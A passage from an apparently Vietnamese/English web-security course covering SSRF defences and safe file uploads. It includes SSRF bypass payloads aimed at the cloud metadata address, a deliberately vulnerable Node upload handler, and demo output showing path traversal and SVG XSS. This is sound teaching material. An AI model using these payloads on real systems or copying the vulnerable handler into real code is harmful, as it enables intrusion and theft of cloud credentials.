      <td>Một điểm <em>open redirect</em> trên đối tác nằm trong allowlist (<code>https://partner.example/go?next=http://169.254.169.254/...</code>) trả <code>302 Found</code> kéo thẳng vào metadata</td>
      <td>Chặn mọi chuyển hướng <code>3xx</code> (<code>Redirect.NEVER</code>), hoặc chạy lại trọn bộ kiểm tra + ghim IP ở từng chặng nhảy</td>
    </tr>
    <tr>
      <td>Kiểm tra bằng một trình phân tích URL / regex, rồi truyền chuỗi gốc cho HTTP client khác</td>
      <td>Sai khác giữa hai trình phân tích URL (<code>http://safe.example@169.254.169.254/</code> hay <code>http://169.254.169.254&#92;@safe.example/</code>): validator thấy <code>safe.example</code> còn client gọi <code>169.254.169.254</code></td>
      <td>Phân tích đúng một lần bằng bộ phân tích chuẩn (<code>new URL()</code>), cấm <code>user:pass@</code> và dấu gạch ngược, rồi truyền thành phần đã tách + IP đã ghim thẳng cho tầng gọi mạng</td>
    </tr>
    <tr>
      <td>Chỉ kiểm IPv4 mà quên mất IPv6</td>
      <td><code>http://[::1]/</code>, <code>http://[fd00::1]/</code>, <code>http://[::ffff:169.254.169.254]/</code>, NAT64 <code>64:ff9b::</code></td>
      <td>Khai triển đủ IPv6, chặn loopback/ULA/link-local/multicast, và bóc IPv4-mapped cùng NAT64 đưa ngược về luật IPv4</td>
    </tr>
    <tr>
      <td>Chỉ bật AWS IMDSv2 rồi bỏ mặc lỗi SSRF trong code</td>
      <td>Kẻ xấu vẫn bắc cầu vào API quản trị <code>10.x</code> nội bộ, Redis, Elasticsearch hoặc quét cổng nội bộ</td>
      <td>Kết hợp IMDSv2 với <code>safeFetch</code> ở tầng ứng dụng, xác thực dịch vụ nội bộ và tường lửa chiều đi</td>
    </tr>
    <tr>
      <td>Trả nguyên phản hồi từ nguồn ngoài mà không giới hạn dung lượng hay <code>Content-Type</code></td>
      <td>Kẻ xấu trả về tệp 10 GB gây sập tràn RAM (xem <a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Bài 6.4</a>) hoặc trả <code>text/html</code> chứa script độc (XSS)</td>
      <td>Ép chặt timeout, ngắt luồng ngay khi vượt <code>maxBytes</code>, và áp danh sách trắng <code>Content-Type</code></td>
    </tr>
  </tbody>
</table>

<h3>9. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"CSRF khác SSRF ở điểm nào, và SSRF nằm ở đâu trong OWASP Top 10:2025?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Trong CSRF, kẻ tấn công lừa <em>trình duyệt của nạn nhân</em> gửi request mang theo cookie phiên của họ. Trong SSRF (CWE-918), kẻ tấn công ép <em>máy chủ backend</em> gửi request từ bên trong mạng nội bộ tới những đích như Cloud Metadata (<code>169.254.169.254</code>) hay dịch vụ đứng sau tường lửa. Trong OWASP Top 10:2025, SSRF đã được gộp vào <strong>A01:2025 Broken Access Control</strong> (ở bản 2021 từng đứng riêng là <strong>A10:2021</strong>).</li>
  <li><strong>"Ứng dụng bên anh có tính năng Link Preview phải tải được mọi website công khai nên không ghi cứng danh sách trắng tên miền được. Em phòng chống SSRF thế nào?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Kết hợp 5 chốt chặn: (1) chỉ cho <code>https:</code> và cổng <code>443</code>, cấm <code>user:pass@</code> trong URL; (2) phân giải toàn bộ bản ghi DNS A/AAAA và chặn mọi dải riêng tư/loopback/CGNAT/link-local/IPv6-mapped; (3) <strong>ghim IP</strong> đã duyệt vào thẳng socket chiều đi để chặn DNS rebinding; (4) tắt tự động theo redirect 3xx (hoặc kiểm lại từng chặng) và giới hạn timeout + dung lượng <code>maxBytes</code>; (5) cô lập worker đó sau tường lửa/proxy chiều đi đồng thời bật bắt buộc AWS IMDSv2.</li>
  <li><strong>"Blind SSRF là gì, và tại sao vẫn nguy hiểm dù API không hề trả nội dung trang đích về cho người gọi?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Ở Blind SSRF, server vẫn gọi ra URL nhưng không trả phản hồi về cho kẻ tấn công. Dù vậy, kẻ xấu vẫn xác nhận được kết nối qua kênh phụ Out-of-Band (DNS/HTTP callback), dò cổng mở nội bộ bằng chênh lệch thời gian/lỗi trả về, hoặc kích hoạt các thao tác thay đổi dữ liệu trên endpoint nội bộ không xác thực — nên Blind SSRF vẫn bắt buộc áp dụng đầy đủ danh sách trắng/ghim IP và tường lửa chiều đi.</li>
  <li><strong>"AWS IMDSv2 khác IMDSv1 ở điểm nào, và tại sao chỉ bật IMDSv2 thôi vẫn CHƯA đủ để xử lý SSRF?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> IMDSv1 trả lời mọi yêu cầu HTTP <code>GET</code> thuần tới <code>169.254.169.254</code>, nên chỉ một đòn GET SSRF kiểm soát URL là lấy được khoá IAM tạm của máy ảo EC2. IMDSv2 bắt buộc quy trình bắt tay phiên 2 bước: trước hết gọi <code>PUT /latest/api/token</code> kèm header <code>X-aws-ec2-metadata-token-ttl-seconds</code> để lấy token, rồi gắn token đó vào header <code>X-aws-ec2-metadata-token</code> trên các lệnh <code>GET</code> (cùng giới hạn bước nhảy IP, thường là 1, để cản container/proxy chuyển tiếp). Dù IMDSv2 chặn được GET SSRF đơn giản nhắm vào metadata AWS, <strong>chỉ bật IMDSv2 vẫn chưa đủ</strong> vì: (1) kẻ tấn công vẫn dùng SSRF bắc cầu vào dịch vụ VPC nội bộ, trang admin trên localhost, Redis hay container Docker anh em (như Demo 1 Case 4); (2) vẫn thực hiện được quét cổng bằng Blind SSRF; và (3) nếu ứng dụng để hở tuỳ biến method/header HTTP thì vẫn có thể chạm tới IMDSv2. Luôn kết hợp IMDSv2 với vá SSRF trong mã ứng dụng và tường lửa egress.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
<ol>
  <li>Chạy lần lượt cả bốn script cục bộ để tận mắt quan sát đòn khai thác, các chiêu vượt danh sách đen, bản vá chuẩn production và bộ test tự động ngay trên máy bạn:<br>
  <code>node chay/sec-6-1-ssrf/01-ssrf-loi-va-khai-thac.mjs</code><br>
  <code>node chay/sec-6-1-ssrf/02-vuot-danh-sach-den-va-redirect.mjs</code><br>
  <code>node chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code><br>
  <code>node --test chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code></li>
  <li>Mở tệp <code>chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code> và tìm dòng ghi chú <code>// TODO (Bai tap Thuc hanh)</code> bên trong hàm <code>safeFetch</code>.</li>
  <li>Thêm tham số tuỳ chọn <code>allowedContentTypes = null</code> (một <code>Set</code>, ví dụ <code>new Set(['application/json', 'text/plain'])</code>). Bên trong <code>enforceResponsePolicy(res)</code> (và cả nhánh xử lý phản hồi thật của <code>http/https</code>), đọc kiểu MIME chuẩn hoá từ <code>res.headers['content-type']</code> (cắt bỏ phần sau dấu <code>;</code> như <code>; charset=utf-8</code>, chuyển chữ thường và <code>trim()</code>). Nếu có truyền <code>allowedContentTypes</code> mà không chứa kiểu MIME đó, ném <code>new SsrfBlockedError('UNEXPECTED_CONTENT_TYPE', ...)</code>.</li>
  <li>Mở tệp <code>chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code> và viết thêm <strong>Test #9</strong> kiểm chứng rằng <code>safeFetch</code> từ chối phản hồi trả <code>content-type: text/html; charset=utf-8</code> với mã lỗi <code>UNEXPECTED_CONTENT_TYPE</code> khi đặt <code>allowedContentTypes: new Set(['application/json'])</code>, đồng thời cho đi qua bình thường với <code>application/json; charset=utf-8</code>.</li>
  <li><em>Thử nghiệm curl thực tế (tuỳ chọn):</em> chạy <code>node chay/sec-6-1-ssrf/05-lab-http-cuc-bo.mjs</code> ở một cửa sổ terminal (<code>127.0.0.1:18561</code> là app LabFlow có lỗi nhận lệnh <code>curl</code>; <code>127.0.0.1:18562</code> là dịch vụ metadata giả lập bị gọi SSRF tới), gửi lệnh <code>curl</code> in sẵn ở cửa sổ terminal thứ hai để xem <code>:18561</code> làm lộ dữ liệu từ <code>:18562</code>, rồi bấm <code>Ctrl+C</code> dừng server.</li>
</ol>
<p><strong>Đạt khi:</strong> chạy lệnh <code>node --test chay/sec-6-1-ssrf/04-test-hoi-quy-ssrf.mjs</code> báo xanh <code>tests 9</code>, <code>pass 9</code>, <code>fail 0</code>, và chạy <code>node chay/sec-6-1-ssrf/03-phong-thu-ssrf-chuan-production.mjs</code> vẫn in đúng 1 dòng <code>PASS</code> và 7 dòng <code>BLOCK</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">SSRF (Giả mạo yêu cầu phía máy chủ)</span><span class="v">Lỗ hổng cho phép kẻ tấn công ép máy chủ backend gửi yêu cầu mạng tới các đích nội bộ hoặc đám mây ngoài ý muốn (CWE-918; OWASP A01:2025).</span></div>
  <div class="kv"><span class="k">IMDS / IMDSv2 (Dịch vụ siêu dữ liệu máy ảo)</span><span class="v">Endpoint HTTP của hypervisor đám mây tại <code>169.254.169.254</code> cung cấp cấu hình máy ảo và khoá IAM tạm thời; IMDSv2 bắt buộc lấy token phiên qua lệnh <code>PUT</code> để chặn GET SSRF đơn giản.</span></div>
  <div class="kv"><span class="k">Link-local address (Địa chỉ liên kết nội hạt — 169.254.0.0/16)</span><span class="v">Dải IPv4 không định tuyến ra Internet (RFC 3927), chỉ liên lạc được bên trong máy/liên kết cục bộ — ngoài Internet không thấy nhưng máy chủ bên trong máy ảo cloud lại gọi được.</span></div>
  <div class="kv"><span class="k">Allowlist vs. Denylist (Danh sách trắng và Danh sách đen)</span><span class="v">Danh sách trắng chỉ cho phép đúng giao thức, cổng và tên miền đã duyệt (an toàn mặc định); danh sách đen cố liệt kê chuỗi xấu nhưng dễ bị vượt bằng IP biến thể, redirect và IPv6.</span></div>
  <div class="kv"><span class="k">DNS Rebinding (Đổi ánh xạ DNS giữa chừng / TOCTOU)</span><span class="v">Lỗi đua thời gian giữa lúc kiểm tra và lúc dùng: tên miền TTL=0 trả IP công khai ở lần kiểm #1 rồi lật sang IP nội bộ/metadata khi HTTP client mở kết nối #2.</span></div>
  <div class="kv"><span class="k">IP Pinning (Ghim cứng địa chỉ IP)</span><span class="v">Ép socket TCP chiều đi kết nối thẳng tới đúng IP đã vượt qua vòng kiểm duyệt DNS (nhờ <code>lookup</code> / <code>DnsResolver</code> tuỳ chỉnh), triệt tiêu DNS rebinding.</span></div>
  <div class="kv"><span class="k">Blind SSRF (SSRF mù)</span><span class="v">Dạng SSRF mà máy chủ đi gọi URL hộ nhưng không trả nội dung phản hồi cho kẻ xấu — vẫn bị khai thác qua kênh OOB, đo thời gian quét cổng và gửi lệnh đổi trạng thái nội bộ.</span></div>
  <div class="kv"><span class="k">Egress Firewall / Proxy (Tường lửa / Proxy chiều đi)</span><span class="v">Lớp bảo vệ tầng mạng kiểm soát lưu lượng đi ra từ máy chủ, chặn mọi gói tin hướng vào dải RFC 1918, loopback và địa chỉ Cloud Metadata.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>SSRF (CWE-918, gộp vào <strong>OWASP A01:2025 Broken Access Control</strong>, trước đây là <strong>A10:2021</strong>) cho phép người ngoài lợi dụng vị trí mạng đặc quyền của backend để gọi tới <code>169.254.169.254</code> và các dịch vụ nội bộ sau tường lửa.</li>
  <li>Đừng bao giờ tin danh sách đen dạng chuỗi: IP thập phân (<code>2130706433</code>, <code>2852039166</code>), IP rút gọn/hex/bát phân, IPv4-mapped IPv6 (<code>::ffff:a9fe:a9fe</code>), chuyển hướng HTTP 302 và DNS rebinding đều xuyên thủng nó dễ dàng.</li>
  <li>Khi đích đến đã biết trước, hãy tránh nhận URL (chỉ nhận ID) hoặc áp dụng <strong>Danh sách trắng tên miền</strong> khớp chính xác kèm chỉ-HTTPS và cổng 443.</li>
  <li>Khi bắt buộc tải URL công khai bất kỳ, phải kiểm <em>mọi</em> bản ghi IPv4/IPv6 sau DNS trước toàn bộ dải riêng tư/link-local/CGNAT/NAT64, <strong>ghim cứng IP đã duyệt vào socket</strong>, chặn tự động theo <code>3xx</code> redirect, và khoá chặt timeout cùng dung lượng phản hồi.</li>
  <li>Phòng thủ nhiều lớp tới cả tầng cloud và mạng: bật bắt buộc <strong>AWS IMDSv2</strong>, yêu cầu xác thực trên mọi dịch vụ nội bộ, và đưa lưu lượng gọi URL lạ đi qua tường lửa/proxy chiều đi tách biệt.</li>
  <li>Khoá chặt mọi luật phòng chống SSRF bằng test hồi quy tự động (<code>node --test</code>) và tuyệt đối không trả thông báo lỗi TCP nội bộ ra cho client.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP SSRF Prevention Cheat Sheet</span><span class="lc-sub">Tài liệu tham khảo chuẩn mực phân tách rõ bài toán danh sách trắng với URL công khai bất kỳ, ghim DNS và cô lập tầng mạng.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/ssrf" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — SSRF</span><span class="lc-sub">Kho lab tương tác miễn phí luyện SSRF cơ bản, vượt bộ lọc, lợi dụng open redirect và kỹ thuật Blind SSRF ngoài luồng.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/918.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏷️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-918: Server-Side Request Forgery (SSRF)</span><span class="lc-sub">Định nghĩa chính thức của lỗ hổng, các mẫu tấn công và nhóm biện pháp khắc phục được dẫn chiếu trong CVE và báo cáo audit.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Tài liệu chính thức bản 2025 giải thích cách SSRF được gộp vào A01:2025 Broken Access Control.</span></span>
</a>
<a class="link-card" href="https://owasp.org/API-Security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔌</span>
  <span class="lc-body"><span class="lc-title">OWASP API Security Top 10 (API7:2023 SSRF)</span><span class="lc-sub">Vì sao các API webhook, microservice và nhập dữ liệu từ URL hiện đại vẫn là mục tiêu hàng đầu của SSRF.</span></span>
</a>
<a class="link-card" href="https://nodejs.org/api/http.html" target="_blank" rel="noopener">
  <span class="lc-ico">🟢</span>
  <span class="lc-body"><span class="lc-title">Tài liệu chính thức Node.js — node:http (custom lookup &amp; timeout)</span><span class="lc-sub">Tham khảo chi tiết tuỳ chọn http.request, bao gồm hàm callback lookup tuỳ chỉnh dùng để ghim IP vào socket.</span></span>
</a>
<a class="link-card" href="/courses/cloud-aws">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">Khoá học: Cloud Fundamentals (AWS)</span><span class="lc-sub">Đọc thêm về IAM Role trên EC2, IMDSv2, subnet VPC và Security Group tạo nên Lớp 4 và Lớp 5 trong phòng thủ SSRF.</span></span>
</a>
<a class="link-card" href="/courses/network-security">
  <span class="lc-ico">🧱</span>
  <span class="lc-body"><span class="lc-title">Khoá học: Network Security &amp; Zero Trust</span><span class="lc-sub">Đào sâu tường lửa chiều đi (egress firewall), mạng con riêng tư và xác thực Zero Trust giữa các dịch vụ nội bộ.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.2 — Safe file uploads|||6.2 — Tải file lên an toàn",
      slug: "sec-6-2-upload",
      type: "LESSON",
      isFreePreview: true,
      description: "Xây dựng luồng tải file lên an toàn chuẩn production (CWE-434; OWASP Top 10:2025 A06/A02/A01/A05): kiểm kiểu file thật bằng magic bytes và tái mã hoá ảnh, chặn bom pixel và giới hạn kích thước theo stream, lưu trữ cô lập bằng UUID trên Cloudflare R2/AWS S3 với chốt bảo vệ Presigned URL và kiểm quyền sở hữu, không bao giờ thực thi file tải lên trên server lẫn trình duyệt trên Node.js và Spring Boot, kèm 4 demo chạy thật và 8 test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.2 · Safe file uploads</span>
<h2>Never trust a file by its cover — validating, sizing, storing on R2/S3, and never executing uploads</h2>
<p class="lead">In <a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>, you saw what happens when your server blindly fetches a URL supplied by a user. Now look at the sibling feature sitting in almost every real web application: <strong>file uploads</strong> — user avatars, student PDF assignments, project issue attachments, resumes, and short videos. A file uploaded by a stranger is raw, untrusted bytes entering your infrastructure. If your backend trusts the filename extension, trusts the HTTP <code>Content-Type</code> header, skips streaming size limits, writes straight to <code>public/uploads/</code>, or signs a careless cloud upload URL, one innocent-looking file can turn into <strong>Remote Code Execution (RCE)</strong>, <strong>Stored XSS</strong>, <strong>arbitrary file overwrite</strong>, or a <strong>memory/disk outage</strong>. Tracked primarily as <strong>CWE-434</strong> (<em>Unrestricted Upload of File with Dangerous Type</em>), insecure file uploads cut straight across <strong>OWASP Top 10:2025</strong> — touching <strong>A06:2025 Insecure Design</strong> (previously A04:2021), <strong>A02:2025 Security Misconfiguration</strong> (previously A05:2021), <strong>A01:2025 Broken Access Control</strong> (same slot as A01:2021), and <strong>A05:2025 Injection</strong> (previously A03:2021). In this lesson you will break a naive upload handler four different ways locally, inspect real binary magic bytes and PNG pixel bombs, design a Cloudflare R2 / AWS S3 upload pipeline with Presigned URL guards and safe download headers in both Node.js and Spring Boot, and lock it down with eight automated regression tests.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every malicious payload in this lesson (spoofed HTML, SVG XSS, path traversal filenames, oversized buffers, and pixel-flood headers) runs strictly inside temporary directories or on <code>127.0.0.1</code> on your own machine. Never test upload exploits, web shells, or decompression bombs against university portals, classmates' deployments, or production websites without explicit written permission.</div>

<h3>1. Why file upload is a goldmine for attackers — from zero with an everyday picture</h3>
<p>Start with an everyday mental model: <strong>airport luggage security</strong>. When you check a suitcase at the airport, you can tie a paper luggage tag on the handle that says <em>"Soft T-shirts — 5 kg"</em>. Does airport security glance at your paper tag, smile, and toss the suitcase straight into the passenger cabin? Of course not! They enforce five independent checks:</p>
<ol>
  <li><strong>X-ray the actual contents</strong> — never trust the paper tag on the outside.</li>
  <li><strong>Weigh it on a physical scale</strong> — never trust the weight you wrote down.</li>
  <li><strong>Print a machine-generated barcode tag</strong> — never let passengers write their own routing codes like <code>../../cockpit</code>.</li>
  <li><strong>Lock it in a separate cargo hold</strong> — isolated from the cockpit and passenger seats.</li>
  <li><strong>Keep everything powered off during the flight</strong> — nothing inside luggage is allowed to execute.</li>
</ol>
<p>On the web, a file's extension (<code>.jpg</code>) and HTTP <code>Content-Type</code> header (<code>image/jpeg</code>) are just that paper tag — the client can type anything they want. Your server's local filesystem and webroot are the cockpit, and your users' browsers are the passenger cabin. Safe file uploads mean enforcing all five airport checks in code and architecture.</p>

<p><strong>Where do developers accidentally ship broken file uploads in campus projects (SWP391), OJT internships, and production apps?</strong></p>
<ul>
  <li><strong>User profile avatars:</strong> accepting any file whose extension ends in <code>.png</code> or whose MIME starts with <code>image/</code> (forgetting that <code>image/svg+xml</code> is executable XML!).</li>
  <li><strong>Assignment / CV / invoice PDF uploads:</strong> saving files with the original filename (<code>req.file.originalname</code>) inside a local <code>public/uploads/</code> directory served by Express or Nginx.</li>
  <li><strong>Presigned direct uploads to R2/S3:</strong> signing whatever <code>Content-Type</code> the frontend requests, or trusting the storage <code>key</code> sent to a <code>/complete</code> endpoint without checking who owns it.</li>
  <li><strong>"Import image from URL":</strong> combining SSRF (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">Lesson 6.1</a>) with an unvalidated file write — bypassing the upload route's validation completely!</li>
</ul>

<p><strong>What if a student says: "I already put <code>&lt;input type="file" accept=".png,.jpg" /&gt;</code> in React and checked <code>file.size &lt; 2MB</code> in TypeScript before calling the API — isn't that enough?"</strong> Not even close. Frontend validation is purely for <em>user experience</em> (saving honest users from waiting on a doomed upload). An attacker does not use your React form at all — they send a raw <code>curl</code> request, replay a modified request in DevTools/Burp Suite, or run a 5-line Node script straight against your API endpoint. Every real security check MUST live on the server and storage layer.</p>

<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Stage 1</span><span class="lz-t">Surface check only</span><span class="lz-d">Backend only checks <code>.jpg</code> extension or <code>Content-Type: image/*</code> header, ignoring the real bytes inside.</span></div>
  <div class="lz-step"><span class="lz-k">Stage 2</span><span class="lz-t">Unchecked filename &amp; size</span><span class="lz-d">Backend joins <code>req.file.originalname</code> into <code>public/uploads/</code> and trusts client-declared sizes instead of counting real streamed bytes.</span></div>
  <div class="lz-step"><span class="lz-k">Stage 3</span><span class="lz-t">Saved in trusted zone</span><span class="lz-d">The disguised script, SVG, or path-traversal file lands inside webroot or on the same origin that holds user cookies.</span></div>
  <div class="lz-step"><span class="lz-k">Stage 4</span><span class="lz-t">Execution or outage</span><span class="lz-d">Server executes a web shell (RCE), victim's browser executes uploaded HTML/SVG (Stored XSS), or memory/disk fills up (DoS).</span></div>
</div>

<p><img src="https://media.cuongthai.com/images/courses/web-security/sec-6-2-upload-a1.webp" alt="Comparison between unsafe upload checks that only inspect the outer filename or MIME header versus a secure X-ray magic-byte validator and image re-encoder storing verified files in an isolated cloud vault."></p>
<p><em>Above:</em> the difference between trusting a file's outer tag versus inspecting its real inner structure, re-encoding images, and storing every upload in an isolated cloud vault away from your app server.</p>

<p>Here are the four major damage classes caused by unsafe file uploads and how they map to <strong>OWASP Top 10:2025</strong> (with 2021 mappings noted for interviews):</p>
<table>
  <thead>
    <tr>
      <th>Attack class</th>
      <th>What the attacker uploads</th>
      <th>Real impact</th>
      <th>OWASP Top 10:2025 (and 2021) / CWE</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td><strong>Server-side execution (Web Shell / Parser RCE)</strong></td>
      <td><code>.php</code>, <code>.jsp</code>, <code>.mjs</code> in webroot, or crafted image targeting ImageMagick/ExifTool</td>
      <td>Full Remote Code Execution (RCE) on the backend server</td>
      <td>A06:2025 Insecure Design (A04:2021) &amp; A02:2025 Misconfiguration (A05:2021) · CWE-434</td>
    </tr>
    <tr>
      <td><strong>Browser-side execution (Stored XSS)</strong></td>
      <td><code>.svg</code> (<code>image/svg+xml</code>), <code>.html</code>, <code>.js</code>, or MIME polyglot served on app origin</td>
      <td>Steals victim sessions/data, bypasses CSP on same origin (<a href="/courses/web-security/learn?lessonSlug=sec-2-4-csp">Lesson 2.4</a>)</td>
      <td>A05:2025 Injection (A03:2021) · CWE-79 &amp; CWE-434</td>
    </tr>
    <tr>
      <td><strong>Path Traversal / Key Hijacking</strong></td>
      <td>Filename <code>../../config/routes.mjs</code>, Zip Slip archive, or another user's R2 key on <code>/complete</code></td>
      <td>Overwrites server config/code or deletes another user's files</td>
      <td>A01:2025 Broken Access Control (A01:2021) · CWE-22 &amp; CWE-639</td>
    </tr>
    <tr>
      <td><strong>Resource Exhaustion (DoS / Billing Spike)</strong></td>
      <td>Multi-GB <code>Transfer-Encoding: chunked</code> stream (no <code>Content-Length</code>) or forged client-declared size, 50,000&times;50,000 PNG pixel bomb, orphan R2 objects</td>
      <td>Out-of-memory crash, disk full killing DB, or cloud storage bill spike</td>
      <td>A06:2025 Insecure Design (A04:2021) &amp; A10:2025 Exceptional Conditions · CWE-400 / CWE-409</td>
    </tr>
  </tbody>
</table>

<h3>2. See four classic upload vulnerabilities break on your machine</h3>
<p>Never take security rules on faith — run them and watch the naive handler collapse in front of your eyes. The script below (<code>chay/sec-6-2-upload/01-upload-loi-va-khai-thac.mjs</code>) simulates a classic student backend that writes into a temporary <code>public/uploads/</code> directory (and deletes that temp directory in <code>finally</code> so your disk stays spotless). It commits the four mistakes seen most often in first-time Node.js and Spring Boot projects:</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-6-2-upload/01-upload-loi-va-khai-thac.mjs (core excerpt — full file in repo)</span>
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';

const workDir = fs.mkdtempSync(path.join(os.tmpdir(), 'labflow-upload-vuln-'));
const uploadDir = path.join(workDir, 'public', 'uploads');
const configDir = path.join(workDir, 'config');
fs.mkdirSync(uploadDir, { recursive: true });
fs.mkdirSync(configDir, { recursive: true });
fs.writeFileSync(path.join(configDir, 'routes.mjs'), '// system config&#92;nexport const adminEnabled = false;&#92;n');

function naiveUploadHandler({ originalName, declaredContentType, declaredLength, chunks }) {
  <span class="tok-comment">// BUG 1: blindly trusts client-supplied Content-Type header</span>
  if (!declaredContentType.startsWith('image/')) {
    return { status: 400, error: 'Only image/* allowed' };
  }
  <span class="tok-comment">// BUG 2: blindly trusts a client-declared size (e.g. form field / custom header) instead of counting actual streamed bytes</span>
  const MAX_BYTES = 1024 * 1024; <span class="tok-comment">// 1 MB</span>
  if (declaredLength &gt; MAX_BYTES) {
    return { status: 413, error: 'File too large' };
  }
  const body = Buffer.concat(chunks);
  <span class="tok-comment">// BUG 3: joins raw client filename into public/uploads (Path Traversal!)</span>
  const destPath = path.join(uploadDir, originalName);
  fs.writeFileSync(destPath, body);
  <span class="tok-comment">// BUG 4: serves back with client's Content-Type on the app's own origin</span>
  return {
    status: 201,
    savedTo: path.relative(workDir, destPath),
    publicUrl: &#96;/uploads/&#36;{originalName}&#96;,
    servedContentType: declaredContentType,
    actualBytesWritten: body.length,
  };
}</code></pre>
<p>Run <code>node chay/sec-6-2-upload/01-upload-loi-va-khai-thac.mjs</code> on your terminal and read every single line of real output:</p>
<div class="out">=== DEMO 1: 4 LO HONG UPLOAD CO DIEN (MO PHONG CUC BO) ===

[1] Gia mao Content-Type (HTML mang nhan image/png):
    Ket qua: {"status":201,"savedTo":"public/uploads/avatar.html","publicUrl":"/uploads/avatar.html","servedContentType":"image/png","actualBytesWritten":78}
    Ruot thuc te 16 byte dau: &lt;!DOCTYPE html&gt;&lt;

[2] SVG chua JavaScript (image/svg+xml lot qua check image/*):
    Ket qua: {"status":201,"savedTo":"public/uploads/lab-diagram.svg","publicUrl":"/uploads/lab-diagram.svg","servedContentType":"image/svg+xml","actualBytesWritten":78}
    Nguy hiem: trinh duyet mo /uploads/lab-diagram.svg se chay onload=alert(document.domain)!

[3] Path traversal qua ten file ../../config/routes.mjs:
    Ket qua: {"status":201,"savedTo":"config/routes.mjs","publicUrl":"/uploads/../../config/routes.mjs","servedContentType":"image/jpeg","actualBytesWritten":64}
    Noi dung config/routes.mjs sau khi bi ghi de:
    // BI GHI DE BOI KE TAN CONG! | export const adminEnabled = true;

[4] Tin kich thuoc client tu khai (khai 512 B, gui that 2.5 MB):
    Ket qua: {"status":201,"savedTo":"public/uploads/huge.jpg","publicUrl":"/uploads/huge.jpg","servedContentType":"image/jpeg","actualBytesWritten":2621440}
    Vuot han muc 1 MB gap: 2.5 lan!</div>

<p>Look closely at what just happened — all four attacks returned <code>201 Created</code>! In <strong>[1]</strong>, pure HTML/JS slipped straight in because the attacker sent <code>Content-Type: image/png</code>; when Nginx or Express static middleware later serves <code>avatar.html</code> by its extension, the browser renders it as an HTML page on your domain. In <strong>[2]</strong>, the attacker did not even need to lie: <code>image/svg+xml</code> legitimately starts with <code>image/</code>! In <strong>[3]</strong>, <code>path.join(uploadDir, '../../config/routes.mjs')</code> walked right out of <code>public/uploads/</code> and overwrote <code>config/routes.mjs</code> (the exact Path Traversal pattern you learned in <a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Lesson 1.3</a>). And in <strong>[4]</strong>, Demo 1 simulates the classic mistake of trusting a <strong>client-declared size</strong> (such as a <code>fileSize</code> form field, a custom header like <code>X-File-Size</code>, or per-part metadata in multipart uploads) instead of counting actual streamed bytes: the client claimed 512 bytes while 2.5 MB poured into RAM. <em>Note on real HTTP:</em> on the wire, Nginx and Node strictly cut an HTTP body at the declared <code>Content-Length</code> (extra bytes are rejected or treated as the next request), so real HTTP attacks bypass size checks either by sending <code>Transfer-Encoding: chunked</code> with <em>no</em> <code>Content-Length</code> header at all, or by falsifying a client-declared size field/header that your handler trusts.</p>

<div class="pitfall co-tieu-de"><p><strong>Trap — treating SVG (<code>image/svg+xml</code>) like a harmless image format.</strong> Many developers allow <code>image/*</code> for avatars, logos, or diagram uploads because SVG looks crisp at any zoom level. Under the hood, an SVG is an <strong>XML document</strong> that natively supports <code>&lt;script&gt;</code> tags and event handlers like <code>onload="..."</code>. If your app serves an uploaded SVG inline on the same origin (for example <code>https://labflow.example/uploads/logo.svg</code>), opening that URL runs arbitrary JavaScript with full access to that origin's session and API — instant Stored XSS (<a href="/courses/web-security/learn?lessonSlug=sec-2-1-cac-loai">Lesson 2.1</a>)! Never allow raw SVG uploads for user avatars; if your product genuinely needs users to store SVG files as attachments, downgrade their served <code>Content-Type</code> to <code>application/octet-stream</code> with <code>Content-Disposition: attachment</code>, or sanitize them server-side and serve from an isolated sandbox domain.</p></div>

<h3>3. Real file type: Magic bytes, Polyglots, and why image re-encoding seals the deal</h3>
<p>If you cannot trust the filename extension (<code>.png</code>) and cannot trust the HTTP <code>Content-Type</code> header, how does a computer know what a file <em>really</em> is? By reading its <strong>Magic bytes</strong> (also called a <em>file signature</em>): the fixed sequence of bytes at the very beginning of almost every binary format specification.</p>
